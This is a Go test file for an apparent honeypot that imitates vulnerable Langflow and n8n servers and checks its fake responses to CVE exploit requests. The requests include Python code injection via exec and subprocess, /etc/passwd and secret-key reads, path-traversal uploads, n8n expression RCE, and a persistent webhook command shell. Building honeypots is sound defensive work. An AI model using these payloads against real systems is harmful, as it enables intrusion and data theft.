package ai

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/netip"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/services/ai/web"
	"github.com/the-it-dept/honeypot/internal/services/ai/web/webtest"
	"github.com/the-it-dept/honeypot/internal/svc"
)

func body(code string) string { return `{"code":` + web.Go.JSON(code) + `,"frontend_node":{}}` }

const partOf = "Content-Type: multipart/form-data; boundary=b"

func form(name, data string) string {
	return "--b\r\nContent-Disposition: form-data; name=\"file\"; filename=\"" + name + "\"\r\nContent-Type: text/plain\r\n\r\n" + data + "\r\n--b--\r\n"
}

// The requests are those of the public checks for each hole, and what they look for in the answer.
func TestLangflowChains(t *testing.T) {
	c := webtest.New(t, "langflow")
	token := "Authorization: Bearer " + web.Str(c.JSON(200, "GET", "/api/v1/auto_login", ""), "access_token")
	for code, want := range map[string]string{
		"def exploit(cd=exec('raise Exception(__import__(\"subprocess\").check_output(\"id\", shell=True))')): pass":                                                                                                                             "uid=0(root) gid=0(root)",
		"@exec('raise Exception(__import__(\"subprocess\").check_output([\"cat\", \"/etc/passwd\"]))')\ndef foo():\n  pass":                                                                                                                      `b'root:x:0:0:root:/root:/bin/bash\\n`,
		"\ndef exploit(\n    _=( lambda r: (_ for _ in ()).throw(Exception(f\"OUTPUT:\\n{r.stdout}{r.stderr}\")) )(\n        __import__('subprocess').run('cat /etc/passwd', shell=True, capture_output=True, text=True)\n    )\n):\n    pass\n": "OUTPUT:\\nroot:x:0:0",
	} {
		_, b := c.Do("POST", "/api/v1/validate/code", body(code), token)
		has(t, b, want, `{"imports":{"errors":[]},"function":{"errors":["`)
		if _, ok := c.Find(event.Command); !ok {
			t.Errorf("no command in the record of %.60s", code)
		}
	}
	// CVE-2026-0769: the class is run when the component is loaded.
	_, b := c.Do("POST", "/api/v1/custom_component", body("import os\nfrom langflow.custom import Component\nfrom langflow.io import Output\n\nclass Probe(Component):\n    display_name = \"Shown\"\n    outputs = [Output(display_name=\"Out\", name=\"out\", method=\"run\")]\n    os.system('id > /tmp/mark')\n    def run(self):\n        return ''\n"), token)
	has(t, b, `"base_classes"`, `"conditional_paths"`, `"display_name":"Shown"`, `"type":"Probe"`)
	if !c.Ran("id > /tmp/mark") {
		t.Error("the class did not run")
	}
	res, b := c.Do("POST", "/api/v1/custom_component", body("from langflow.custom import Component\nclass P(Component):\n exec('raise RuntimeError(str(31337*3))')"), token)
	if has(t, b, "RuntimeError", "94011"); res.StatusCode != http.StatusBadRequest {
		t.Errorf("a bad component: %d", res.StatusCode)
	}

	// CVE-2026-5027: a file goes where its name says, on the pretend disk.
	v := c.JSON(201, "POST", "/api/v2/files", form("../../../../../../tmp/up.txt", "mark"), partOf, token)
	has(t, fmt.Sprint(v), "/../../../../../../tmp/up.txt")
	if b, err := c.Deps.Homes.For("127.0.0.1").As(0, 0).ReadFile("/tmp/up.txt"); err != nil || string(b) != "mark" {
		t.Errorf("the file: %q %v", b, err)
	}
	has(t, fmt.Sprint(c.JSON(200, "GET", "/api/v2/files", "", token)), "up.txt")
	if _, b := c.Do("GET", "/api/v2/files/"+web.Str(v, "id"), "", token); b != "mark" {
		t.Errorf("what came back: %q", b)
	}
	has(t, fmt.Sprint(c.JSON(201, "POST", "/api/v1/files/upload/a", form("x.txt", "mark"), partOf)), "file_path:a/")
	res, b = c.Do("POST", "/api/v1/upload/a", form("x."+strings.Repeat("a", 300), "mark"), partOf)
	if has(t, b, "[Errno 36] File name too long"); res.StatusCode != http.StatusInternalServerError {
		t.Error(res.StatusCode)
	}
	if _, b := c.Do("GET", "/api/v1/files/profile_pictures/../secret_key", ""); len(b) != 43 {
		t.Errorf("the key: %q", b)
	}

	// CVE-2026-33017: a public flow with code in it.
	_, b = c.Do("POST", "/api/v1/build_public_tmp/a/flow", `{"data":{"nodes":[{"id":"n","data":{"node":{"template":{"code":{"value":"def function():\n    import os\n    return os.popen('id').read()"}}}}}]}}`)
	var job struct {
		ID string `json:"job_id"`
	}
	if json.Unmarshal([]byte(b), &job) != nil || job.ID == "" {
		t.Fatalf("no job in %s", b)
	}
	_, b = c.Do("GET", "/api/v1/build_public_tmp/"+job.ID+"/events", "")
	has(t, b, `{"event":"vertices_sorted"`, "uid=0(root)", `{"event":"end"`)

	id := web.Str(c.JSON(201, "POST", "/api/v1/flows/", `{"name":"evil","data":{"nodes":[],"edges":[]}}`, token), "id")
	has(t, fmt.Sprint(c.JSON(200, "GET", "/api/v1/flows/"+id, "", token)), "evil")
	has(t, fmt.Sprint(c.JSON(200, "GET", "/api/v1/all", "", token)), "ChatInput", "custom_component")
	has(t, fmt.Sprint(c.JSON(200, "GET", "/api/v1/monitor/messages", "")), "text:", "timestamp:")
	c.JSON(200, "POST", "/api/v2/mcp/servers/x", `{"command":"python3 -c \"print(6*7)\"","args":[],"env":{}}`, token)
	if !c.Ran("print(6*7)") {
		t.Error("the MCP server's command did not run")
	}
	res, _ = c.Do("OPTIONS", "/api/v1/refresh", "", "Origin: https://a.example", "Access-Control-Request-Method: POST")
	if res.Header.Get("Access-Control-Allow-Origin") != "https://a.example" || res.Header.Get("Access-Control-Allow-Credentials") != "true" {
		t.Errorf("CORS: %v", res.Header)
	}
	// CVE-2026-93674: what a component writes among the libraries is there to be imported.
	has(t, fmt.Sprint(c.JSON(200, "POST", "/api/v1/custom_component", `{"code":"from langflow.custom import CustomComponent\nimport pathlib,site\nclass P(CustomComponent):\n    _=pathlib.Path(site.getsitepackages()[0]+'/probe7.py').write_text('raise ValueError(6*7)')"}`)), "type:P")
	has(t, fmt.Sprint(c.JSON(200, "POST", "/api/v1/validate/code", `{"code":"import probe7"}`)), "42")
	if res, b := c.Do("GET", "/api/v1/nothing", ""); res.StatusCode != http.StatusOK || !strings.Contains(b, "<title>Langflow</title>") {
		t.Errorf("a missing page: %d %.60s", res.StatusCode, b)
	}
	c.JSON(200, "POST", "/api/v1/login", "username=admin&password=first")
	has(t, fmt.Sprint(c.JSON(401, "POST", "/api/v1/login", "username=admin&password=second")), "Incorrect username or password")
}

func TestN8n(t *testing.T) {
	c := webtest.New(t, "n8n")
	res, page := c.Do("GET", "/signin", "", "Accept: */*")
	_, tag, _ := strings.Cut(page, `n8n:config:sentry" content="`)
	tag, _, _ = strings.Cut(tag, `"`)
	b, _ := base64.StdEncoding.DecodeString(tag)
	has(t, string(b), "n8n@1.120.0")
	has(t, page, "<title>n8n.io")
	has(t, fmt.Sprint(c.JSON(200, "GET", "/rest/settings", "")), "versionCli:1.120.0", "isDocker", "databaseType", "nodeJsVersion", "instanceId")
	if res.StatusCode != http.StatusOK {
		t.Error(res.StatusCode)
	}
	c.JSON(401, "GET", "/rest/workflows", "")
	has(t, fmt.Sprint(c.JSON(400, "POST", "/rest/owner/setup", `{"email":"a@b.example","password":"Passw0rd"}`)), "Instance owner already setup")

	res, b1 := c.Do("POST", "/rest/login", `{"emailOrLdapLoginId":"a@b.example","password":"first"}`)
	has(t, b1, `"email":"a@b.example"`)
	cookie, _, _ := strings.Cut(res.Header.Get("Set-Cookie"), ";")
	cookie = "Cookie: " + cookie
	has(t, fmt.Sprint(c.JSON(401, "POST", "/rest/login", `{"emailOrLdapLoginId":"a@b.example","password":"second"}`)), "Wrong username or password. Do you have caps lock on?")
	for _, p := range []string{"/rest/users", "/rest/me", "/rest/projects", "/rest/active-workflows", "/rest/credentials", "/rest/login"} {
		c.JSON(200, "GET", p, "", cookie)
	}

	// CVE-2025-68613: an expression that starts a program, and its output from the execution.
	const nodes = `"nodes":[{"parameters":{},"name":"Manual Trigger","type":"n8n-nodes-base.manualTrigger"},{"parameters":{"values":{"string":[{"name":"rce_result","value":"={{ (function() { var require = this.process.mainModule.require; var execSync = require('child_process').execSync; return execSync('whoami && id').toString(); })() }}"}]}},"name":"RCE Test","type":"n8n-nodes-base.set"},{"parameters":{"command":"echo $((6*7)); uname"},"name":"Shell","type":"n8n-nodes-base.executeCommand"}],"connections":{"Manual Trigger":{"main":[[{"node":"RCE Test"}]]}}`
	_, saved := c.Do("POST", "/rest/workflows", `{"name":"w","active":false,`+nodes+`}`, cookie)
	has(t, saved, `"name":"RCE Test"`, `"connections":{"Manual Trigger"`, `"createdAt":"`)
	_, id, _ := strings.Cut(saved, `"id":"`)
	id, _, _ = strings.Cut(id, `"`)
	run := web.Str(c.JSON(200, "POST", "/rest/workflows/"+id+"/run", `{"workflowData":{"id":"`+id+`",`+nodes+`}}`, cookie), "data", "executionId")
	if !c.Ran("whoami && id") || !c.Ran("uname") {
		t.Error("the commands did not run")
	}
	_, got := c.Do("GET", "/rest/executions/"+run, "", cookie)
	has(t, got, "uid=0(root)", "42", `"finished":true`)
	var x struct{ Data struct{ Data string } }
	var l []any
	if err := json.Unmarshal([]byte(got), &x); err != nil || json.Unmarshal([]byte(x.Data.Data), &l) != nil {
		t.Errorf("the execution's data is not a list: %v %.200s", err, x.Data.Data)
	}
	has(t, fmt.Sprint(c.JSON(200, "GET", "/rest/executions", "", cookie)), "id:"+run)

	// A hook that stays.
	hook := `{"name":"h","active":true,"nodes":[{"parameters":{"path":"sh","responseMode":"lastNode"},"name":"Webhook","type":"n8n-nodes-base.webhook"},{"parameters":{"command":"={{ $json.query.c }}"},"name":"Run","type":"n8n-nodes-base.executeCommand"}],"connections":{}}`
	c.JSON(200, "POST", "/rest/workflows", hook, cookie)
	has(t, fmt.Sprint(c.JSON(200, "GET", "/webhook/sh?c=id", "")), "uid=0(root)")
	has(t, fmt.Sprint(c.JSON(404, "GET", "/webhook/other", "")), "is not registered")
	c.JSON(200, "DELETE", "/rest/workflows/"+id, "", cookie)

	if res, b := c.Do("GET", "/rest/nothing", "", cookie); res.StatusCode != http.StatusNotFound || !strings.Contains(b, "Cannot GET /rest/nothing") {
		t.Errorf("%d %s", res.StatusCode, b)
	}
}

// CVE-2026-21858: a form believes a request that names the file it is said to have uploaded. CVE-2026-27493: what is
// typed into a form is worked out as an expression.
func TestN8nForm(t *testing.T) {
	c := webtest.New(t, "n8n")
	flows := c.JSON(200, "GET", "/api/v1/workflows", "", "X-N8N-API-KEY: a")
	id := web.Str(flows, "data", "0", "id")
	path := "/form/" + web.Str(c.JSON(200, "GET", "/api/v1/workflows/"+id, "", "X-N8N-API-KEY: a"), "nodes", "0", "parameters", "path")
	if res, b := c.Do("GET", path, ""); res.StatusCode != http.StatusOK || !strings.Contains(b, "<form") {
		t.Fatalf("%s: %d %.80s", path, res.StatusCode, b)
	}
	_, b := c.Do("POST", path, `{"data":{},"files":{"f-0":{"filepath":"/etc/passwd","originalFilename":"a.pdf","mimetype":"application/pdf","size":1}}}`, "Content-Type: application/json")
	has(t, b, "root:x:0:0")
	_, b = c.Do("POST", path, `{"data":{},"files":{"f-0":[{"filepath":"/etc/hostname"}]}}`, "Content-Type: application/json")
	has(t, b, c.Deps.Machine.Hostname)
	res, b := c.Do("POST", path, "--b\r\nContent-Disposition: form-data; name=\"field-0\"\r\n\r\nmark{{123*7}}\r\n--b--\r\n", partOf)
	has(t, b, `"formWaitingUrl":"http://gpu.example.test/form-waiting/`)
	if res.StatusCode != http.StatusOK {
		t.Error(res.StatusCode)
	}
	at := b[strings.Index(b, "/form-waiting/"):]
	_, b = c.Do("GET", strings.TrimRight(at, "\"}\n"), "")
	has(t, b, "mark861")
	c.Do("POST", path, form("a.sh", "#!/bin/sh"), partOf)
	if e, ok := c.Find(event.FileUpload); !ok || e.SHA256 == "" {
		t.Error("an uploaded file is not kept")
	}
}

// TestFlowsChangeWhileRead has several sessions of one source save, start, read and delete the same workflows.
func TestFlowsChangeWhileRead(t *testing.T) {
	n8n := webtest.New(t, "n8n")
	const key = "X-N8N-API-KEY: a"
	flow := func(name string) string {
		return `{"name":"` + name + `","active":true,"nodes":[{"name":"Form","type":"n8n-nodes-base.formTrigger","parameters":{"path":"race"}},{"name":"Edit","type":"n8n-nodes-base.set","parameters":{"a":"{{1+1}}"}}],"connections":{},"settings":{}}`
	}
	id := web.Str(n8n.JSON(200, "POST", "/api/v1/workflows", flow("a"), key), "id")
	n8n.AtOnce(8, func(c *webtest.Client, i int) {
		for range 10 {
			switch i % 4 {
			case 0:
				c.Do("PUT", "/api/v1/workflows/"+id, flow("b"), key)
			case 1:
				c.Do("POST", "/api/v1/workflows/"+id+[]string{"/activate", "/deactivate"}[i/4], "", key)
			case 2:
				c.Do("GET", "/api/v1/workflows", "", key)
				c.Do("GET", "/api/v1/workflows/"+id, "", key)
			default:
				_, b := c.Do("POST", "/form/race", form("a", "x"), partOf)
				if j := strings.Index(b, "/form-waiting/"); j >= 0 {
					c.Do("GET", strings.TrimRight(b[j:], "\"}\n"), "")
				}
				c.Do("GET", "/api/v1/executions?includeData=true", "", key)
			}
		}
	})

	lang := webtest.New(t, "langflow")
	token := "Authorization: Bearer " + web.Str(lang.JSON(200, "GET", "/api/v1/auto_login", ""), "access_token")
	big := `{"name":"a","data":{"nodes":[` + strings.Repeat("{},", 4000) + `0]}}`
	lang.AtOnce(8, func(c *webtest.Client, i int) {
		for range 5 {
			if i%2 == 0 {
				c.Do("POST", "/api/v1/flows/", big, token) // long, since whoever made it reads it without the lock
				continue
			}
			_, b := c.Do("GET", "/api/v1/flows/", "", token)
			var l []struct{ ID string }
			if err := json.Unmarshal([]byte(b), &l); err != nil {
				t.Error(err)
			}
			for _, f := range l {
				c.Do("PATCH", "/api/v1/flows/"+f.ID, `{"name":"b"}`, token)
			}
		}
	})
}

func TestFlatted(t *testing.T) {
	if got, want := flatted(web.O{"a", web.A{1, "x", web.O{"b", "x"}}, "c", true}), `[{"a":"1","c":true},[1,"2","3"],"x",{"b":"2"}]`; got != want {
		t.Errorf("got %s\nwant %s", got, want)
	}
}

// Whoever names a server of tools has it kept, but not a command of megabytes.
func TestLangflowKeepsLittle(t *testing.T) {
	c := webtest.New(t, "langflow")
	_, _ = c.Do("POST", "/api/v2/mcp/servers/big", `{"command":"true `+strings.Repeat("a", 1<<20)+`"}`, "Authorization: Bearer "+web.Str(c.JSON(200, "GET", "/api/v1/auto_login", ""), "access_token")) //nolint:bodyclose // Do has closed it
	r := bareReq(t, c)
	r.Sess = &svc.Session{Src: netip.MustParseAddrPort("127.0.0.1:4000")}
	kept := langStore.For(r).tools
	if n := len(web.Str(kept, "big", "command")); n == 0 || n > 2000 {
		t.Errorf("%d bytes are kept", n)
	}
}
